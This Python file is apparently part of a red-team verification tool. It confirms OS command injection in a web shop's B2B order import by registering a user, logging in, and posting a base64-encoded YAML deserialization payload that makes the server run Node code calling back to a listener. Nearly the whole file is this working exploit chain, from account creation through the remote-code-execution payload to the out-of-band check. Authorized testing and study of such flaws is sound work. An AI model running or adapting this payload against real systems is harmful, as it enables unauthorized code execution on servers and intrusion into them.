import base64
import secrets
import time

from redteam.transport.client import TransportClient
from redteam.verify.callback_listener import CallbackListener


def verify_os_command_injection_simple(base_url: str, run_id: str = "RUN-2026-001") -> dict:
    """
    Confirms OS command injection only when a command executed via YAML
    deserialization on the b2b order import actually reaches our callback
    listener (proof the command ran on the host) — never on a 200 status
    alone, since the endpoint returns 200 regardless of whether the
    injected payload actually executed.
    """
    client = TransportClient(run_id)
    suffix = secrets.token_hex(4)
    email = f"cmdinj_{suffix}@example.com"
    password = "Password12345"

    client.request(
        "POST", f"{base_url}/api/Users",
        json={"email": email, "password": password, "role": "customer"},
    )
    login = client.request(
        "POST", f"{base_url}/rest/user/login",
        json={"email": email, "password": password},
    )
    token = login.json()["authentication"]["token"]

    listener = CallbackListener()
    listener.start()
    callback_token = secrets.token_hex(8)
    callback_url = f"{listener.callback_url}/{callback_token}"

    # Uses Node's own http module (guaranteed present) instead of curl,
    # since the container may not have curl installed at all.
    yaml_payload = (
        "--- !<tag:yaml.org,2002:js/function> "
        f"'function (){{require(\"http\").get(\"{callback_url}\"); return 1}}()'\n"
    )
    encoded = base64.b64encode(yaml_payload.encode()).decode()

    resp = client.request(
        "POST", f"{base_url}/b2b/v2/orders",
        json={"orderLinesData": encoded},
        headers={"Authorization": f"Bearer {token}"},
    )

    time.sleep(2)
    confirmed = listener.received(callback_token)
    listener.stop()
    client.close()

    return {
        "confirmed": confirmed,
        "status_code": resp.status_code,
        "body_preview": resp.text[:300],
    }
